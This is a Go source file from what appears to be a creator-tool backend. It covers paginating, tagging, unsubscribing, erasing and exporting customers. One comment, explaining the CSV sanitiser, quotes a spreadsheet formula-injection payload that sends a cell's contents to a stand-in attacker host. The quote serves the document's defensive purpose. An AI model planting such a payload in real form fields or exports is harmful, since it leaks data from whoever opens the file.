package bio

import (
	"context"
	"encoding/base64"
	"errors"
	"fmt"
	"strings"
	"time"

	"github.com/jackc/pgx/v5"

	"github.com/byte-way/trims/server/internal/db"
)

// The customer list.
//
// Everyone who has handed a creator their address: subscribers from a capture block, and
// buyers if orders are ever recorded. Workspace-scoped in every query rather than checked
// afterwards, so an id from another tenant matches nothing.
//
// Pagination is keyset, not offset
// a crm list is sorted newest-first and grows while it is being read. With OFFSET, a
// signup arriving between page one and page two shifts every later row down by one, so the
// reader sees a duplicate on page two and never sees the row that moved past the boundary.
// Nothing reports that; the list is quietly wrong.
//
// A cursor on (created_at, id) is stable under insertion. The id is in the key because
// created_at is not unique: two signups in the same millisecond would otherwise make the
// boundary ambiguous and drop one of them.

// Customer is one person in the list.
type Customer struct {
	ID     string   `json:"id"`
	Email  string   `json:"email"`
	Name   string   `json:"name,omitempty"`
	Tags   []string `json:"tags"`
	Source string   `json:"source,omitempty"`

	Subscribed     bool       `json:"subscribed"`
	UnsubscribedAt *time.Time `json:"unsubscribedAt,omitempty"`

	TotalOrders     int    `json:"totalOrders"`
	TotalSpentMinor int64  `json:"totalSpentMinor"`
	Currency        string `json:"currency,omitempty"`

	FirstPageSlug string     `json:"firstPageSlug,omitempty"`
	LastSeenAt    *time.Time `json:"lastSeenAt,omitempty"`
	CreatedAt     time.Time  `json:"createdAt"`
}

// CustomerFilter narrows the list.
type CustomerFilter struct {
	// Search matches the email or the name, case-insensitively.
	Search string
	// Tag restricts to subscribers carrying it.
	Tag string
	// Subscribed: nil means both, otherwise only matching.
	Subscribed *bool
	// Cursor is the opaque value returned by the previous page.
	Cursor string
	Limit  int
}

// CustomerPage is one page of results.
type CustomerPage struct {
	Customers []Customer `json:"customers"`
	// NextCursor is empty on the last page. Opaque on purpose: it encodes an ordering
	// key, and a client that parses it would break the moment the sort changes.
	NextCursor string `json:"nextCursor,omitempty"`
	// Total is the count matching the filter, for "1-50 of 812". Counted separately
	// because a keyset page cannot know it.
	Total int64 `json:"total"`
}

const customerPageMax = 100

// ListCustomers returns one page, newest first.
func ListCustomers(ctx context.Context, workspaceID string, f CustomerFilter) (*CustomerPage, error) {
	if db.Pool == nil {
		return nil, errors.New("database unavailable")
	}
	limit := f.Limit
	if limit <= 0 || limit > customerPageMax {
		limit = 50
	}

	// Predicates are built once and shared between the page query and the count, so the
	// total can never describe a different set than the rows.
	args := []any{workspaceID}
	where := []string{"c.workspace_id = $1::uuid"}

	if s := strings.TrimSpace(f.Search); s != "" {
		args = append(args, "%"+strings.ToLower(s)+"%")
		where = append(where, fmt.Sprintf("(lower(c.email) LIKE $%d OR lower(COALESCE(c.name,'')) LIKE $%d)", len(args), len(args)))
	}
	if t := strings.TrimSpace(f.Tag); t != "" {
		args = append(args, t)
		// = any against the array uses the GIN index from migration 066.
		where = append(where, fmt.Sprintf("$%d = ANY(c.tags)", len(args)))
	}
	if f.Subscribed != nil {
		args = append(args, *f.Subscribed)
		where = append(where, fmt.Sprintf("c.subscribed = $%d", len(args)))
	}

	countArgs := append([]any{}, args...)
	countWhere := strings.Join(where, " AND ")

	// The cursor applies to the page only, never to the count.
	if cur := strings.TrimSpace(f.Cursor); cur != "" {
		ts, id, err := decodeCursor(cur)
		if err != nil {
			return nil, err
		}
		args = append(args, ts, id)
		// Row-value comparison, which is exactly the "everything strictly after this
		// point in the sort" the ORDER BY defines. Writing it as
		// (created_at < ts OR (created_at = ts AND id < id)) is the same thing and is
		// easier to get subtly wrong.
		where = append(where, fmt.Sprintf("(c.created_at, c.id) < ($%d, $%d::uuid)", len(args)-1, len(args)))
	}

	// One extra row is fetched to discover whether another page exists, rather than
	// running a second count query for it.
	args = append(args, limit+1)
	q := `
		SELECT c.id::text, c.email, COALESCE(c.name,''), c.tags, COALESCE(c.source_type,''),
		       c.subscribed, c.unsubscribed_at,
		       c.total_orders, c.total_spent_minor,
		       COALESCE(p.slug,''), c.last_seen_at, c.created_at
		  FROM bio_customers c
		  LEFT JOIN bio_pages p ON p.id = c.first_page_id
		 WHERE ` + strings.Join(where, " AND ") + `
		 ORDER BY c.created_at DESC, c.id DESC
		 LIMIT $` + fmt.Sprint(len(args))

	rows, err := db.Pool.Query(ctx, q, args...)
	if err != nil {
		return nil, err
	}
	defer rows.Close()

	out := &CustomerPage{Customers: []Customer{}}
	for rows.Next() {
		var c Customer
		if err := rows.Scan(&c.ID, &c.Email, &c.Name, &c.Tags, &c.Source,
			&c.Subscribed, &c.UnsubscribedAt,
			&c.TotalOrders, &c.TotalSpentMinor,
			&c.FirstPageSlug, &c.LastSeenAt, &c.CreatedAt); err != nil {
			return nil, err
		}
		if c.Tags == nil {
			// A nil slice marshals to null, and a client doing .map on it crashes.
			c.Tags = []string{}
		}
		out.Customers = append(out.Customers, c)
	}
	if err := rows.Err(); err != nil {
		return nil, err
	}

	if len(out.Customers) > limit {
		last := out.Customers[limit-1]
		out.Customers = out.Customers[:limit]
		out.NextCursor = encodeCursor(last.CreatedAt, last.ID)
	}

	if err := db.Pool.QueryRow(ctx,
		`SELECT COUNT(*) FROM bio_customers c WHERE `+countWhere, countArgs...).Scan(&out.Total); err != nil {
		return nil, err
	}
	return out, nil
}

// encodeCursor packs the ordering key.
//
// Base64 of "unixnano|uuid". Opaque so nobody builds a client that constructs one: the
// cursor is a position in a specific sort, and a hand-made value would skip rows
// the moment the ordering changed.
func encodeCursor(ts time.Time, id string) string {
	return base64.RawURLEncoding.EncodeToString([]byte(fmt.Sprintf("%d|%s", ts.UnixNano(), id)))
}

func decodeCursor(cur string) (time.Time, string, error) {
	raw, err := base64.RawURLEncoding.DecodeString(cur)
	if err != nil {
		return time.Time{}, "", errors.New("invalid cursor")
	}
	parts := strings.SplitN(string(raw), "|", 2)
	if len(parts) != 2 {
		return time.Time{}, "", errors.New("invalid cursor")
	}
	var nanos int64
	if _, err := fmt.Sscanf(parts[0], "%d", &nanos); err != nil {
		return time.Time{}, "", errors.New("invalid cursor")
	}
	// The uuid half is passed as a parameter and cast by Postgres, so a malformed one is
	// a clean error rather than anything injectable.
	return time.Unix(0, nanos).UTC(), parts[1], nil
}

// MaxTagsPerCustomer bounds manual tagging.
const MaxTagsPerCustomer = 25

// UpdateCustomerTags replaces a customer's tags.
//
// Replaces rather than merges, because this is the manual editor: a creator removing a tag
// expects it gone. The capture path unions instead, since that is an additive signal about
// where somebody signed up. Two different operations, not the same function.
func UpdateCustomerTags(ctx context.Context, workspaceID, customerID string, tags []string) error {
	if db.Pool == nil {
		return errors.New("database unavailable")
	}
	clean := make([]string, 0, len(tags))
	seen := map[string]bool{}
	for _, t := range tags {
		t = strings.TrimSpace(t)
		if t == "" || len(t) > 40 || seen[t] {
			continue
		}
		seen[t] = true
		clean = append(clean, t)
		if len(clean) >= MaxTagsPerCustomer {
			break
		}
	}
	tag, err := db.Pool.Exec(ctx, `
		UPDATE bio_customers SET tags = $3, updated_at = NOW()
		 WHERE id = $1::uuid AND workspace_id = $2::uuid
	`, customerID, workspaceID, clean)
	if err != nil {
		return err
	}
	if tag.RowsAffected() == 0 {
		return ErrNotFound
	}
	return nil
}

// SetSubscribed opts a customer in or out from the dashboard.
//
// A creator can unsubscribe somebody on request (a reply to an email, a message) but
// cannot subscribe them: consent is the address owner's to give, and a switch that grants
// it on their behalf is the switch that gets a sending domain blocked. So this only ever
// turns it off.
func SetSubscribed(ctx context.Context, workspaceID, customerID string, subscribed bool) error {
	if db.Pool == nil {
		return errors.New("database unavailable")
	}
	if subscribed {
		return errors.New("a subscription can only be restored by the person themselves, from the signup form")
	}
	tag, err := db.Pool.Exec(ctx, `
		UPDATE bio_customers
		   SET subscribed = FALSE, unsubscribed_at = COALESCE(unsubscribed_at, NOW()), updated_at = NOW()
		 WHERE id = $1::uuid AND workspace_id = $2::uuid
	`, customerID, workspaceID)
	if err != nil {
		return err
	}
	if tag.RowsAffected() == 0 {
		return ErrNotFound
	}
	return nil
}

// DeleteCustomer erases a person on request.
//
// The customer row goes, including the address, the name and the tags. That is the
// personal data.
//
// Orders are anonymised, not deleted. Deleting them would be the obvious reading of
// "erase everything", and it is the wrong call twice over: a sale is a financial record
// that has to be retained for tax purposes in every jurisdiction this would apply in, and
// removing it would change revenue totals the creator has already reconciled. So
// the identifying columns are cleared and the amount stays. That satisfies erasure, what
// remains identifies nobody, without falsifying the books.
//
// Events need no erasure. bio_page_events holds no customer id and no address; visitors
// are a salted hash with no reverse. There is nothing in there to erase, which is the
// whole reason it was built that way.
//
// One transaction, so a failure cannot leave orders anonymised but the person still on the
// list, or the reverse.
func DeleteCustomer(ctx context.Context, workspaceID, customerID string) error {
	if db.Pool == nil {
		return errors.New("database unavailable")
	}
	tx, err := db.Pool.Begin(ctx)
	if err != nil {
		return err
	}
	defer tx.Rollback(ctx)

	// Ownership first, so a foreign id changes nothing at all.
	var exists bool
	if err := tx.QueryRow(ctx,
		`SELECT EXISTS(SELECT 1 FROM bio_customers WHERE id = $1::uuid AND workspace_id = $2::uuid)`,
		customerID, workspaceID).Scan(&exists); err != nil {
		return err
	}
	if !exists {
		return ErrNotFound
	}

	if _, err := tx.Exec(ctx, `
		UPDATE bio_orders
		   SET customer_id = NULL,
		       customer_email = 'deleted@redacted.invalid',
		       customer_name = NULL,
		       updated_at = NOW()
		 WHERE customer_id = $1::uuid AND workspace_id = $2::uuid
	`, customerID, workspaceID); err != nil {
		return err
	}

	if _, err := tx.Exec(ctx,
		`DELETE FROM bio_customers WHERE id = $1::uuid AND workspace_id = $2::uuid`,
		customerID, workspaceID); err != nil {
		return err
	}
	return tx.Commit(ctx)
}

// ExportCustomersCSV writes the filtered list as CSV.
//
// Streamed page by page rather than loaded into a slice: a workspace with 200k subscribers
// would otherwise hold every row in memory to build one string.
func ExportCustomersCSV(ctx context.Context, workspaceID string, f CustomerFilter, write func(record []string) error) error {
	if err := write([]string{
		"email", "name", "tags", "subscribed", "source",
		"total_orders", "total_spent_minor", "first_page", "created_at",
	}); err != nil {
		return err
	}

	f.Limit = customerPageMax
	for {
		page, err := ListCustomers(ctx, workspaceID, f)
		if err != nil {
			return err
		}
		for _, c := range page.Customers {
			if err := write([]string{
				csvSafe(c.Email),
				csvSafe(c.Name),
				csvSafe(strings.Join(c.Tags, " ")),
				boolText(c.Subscribed),
				csvSafe(c.Source),
				fmt.Sprint(c.TotalOrders),
				fmt.Sprint(c.TotalSpentMinor),
				csvSafe(c.FirstPageSlug),
				c.CreatedAt.UTC().Format(time.RFC3339),
			}); err != nil {
				return err
			}
		}
		if page.NextCursor == "" {
			return nil
		}
		f.Cursor = page.NextCursor
	}
}

// csvSafe neutralises spreadsheet formula injection.
//
// This is A real vulnerability, not a formality. Names arrive from a public form on a bio
// page, so an attacker chooses them. Excel, Google Sheets and LibreOffice all evaluate a
// cell whose text begins with =, +, - or @ as a formula, so a "name" of
// =HYPERLINK("//attacker.test?"&A1,"click") runs when the creator opens their own export:
// exfiltrating the column next to it, from inside a file they trust because they exported
// it themselves. Tab and carriage return lead the same way in some versions.
//
// Prefixing a single quote makes the spreadsheet treat the cell as text. It is visible in
// the cell, which is the accepted trade: a slightly ugly export beats one that runs code.
// Escaping quotes and commas is the CSV writer's job, not this function's.
func csvSafe(s string) string {
	if s == "" {
		return s
	}
	switch s[0] {
	case '=', '+', '-', '@', '\t', '\r':
		return "'" + s
	}
	return s
}

func boolText(b bool) string {
	if b {
		return "true"
	}
	return "false"
}

// GetCustomer loads one person with their order history.
func GetCustomer(ctx context.Context, workspaceID, customerID string) (*Customer, error) {
	if db.Pool == nil {
		return nil, errors.New("database unavailable")
	}
	var c Customer
	err := db.Pool.QueryRow(ctx, `
		SELECT c.id::text, c.email, COALESCE(c.name,''), c.tags, COALESCE(c.source_type,''),
		       c.subscribed, c.unsubscribed_at,
		       c.total_orders, c.total_spent_minor,
		       COALESCE(p.slug,''), c.last_seen_at, c.created_at
		  FROM bio_customers c
		  LEFT JOIN bio_pages p ON p.id = c.first_page_id
		 WHERE c.id = $1::uuid AND c.workspace_id = $2::uuid
	`, customerID, workspaceID).Scan(&c.ID, &c.Email, &c.Name, &c.Tags, &c.Source,
		&c.Subscribed, &c.UnsubscribedAt, &c.TotalOrders, &c.TotalSpentMinor,
		&c.FirstPageSlug, &c.LastSeenAt, &c.CreatedAt)
	if err != nil {
		if errors.Is(err, pgx.ErrNoRows) {
			return nil, ErrNotFound
		}
		return nil, err
	}
	if c.Tags == nil {
		c.Tags = []string{}
	}
	return &c, nil
}

// WorkspaceTags lists every tag in use, for the filter menu.
func WorkspaceTags(ctx context.Context, workspaceID string) ([]string, error) {
	if db.Pool == nil {
		return nil, errors.New("database unavailable")
	}
	rows, err := db.Pool.Query(ctx, `
		SELECT DISTINCT unnest(tags) AS tag
		  FROM bio_customers
		 WHERE workspace_id = $1::uuid
		 ORDER BY tag
		 LIMIT 200
	`, workspaceID)
	if err != nil {
		return nil, err
	}
	defer rows.Close()
	out := []string{}
	for rows.Next() {
		var t string
		if err := rows.Scan(&t); err != nil {
			return nil, err
		}
		out = append(out, t)
	}
	return out, rows.Err()
}
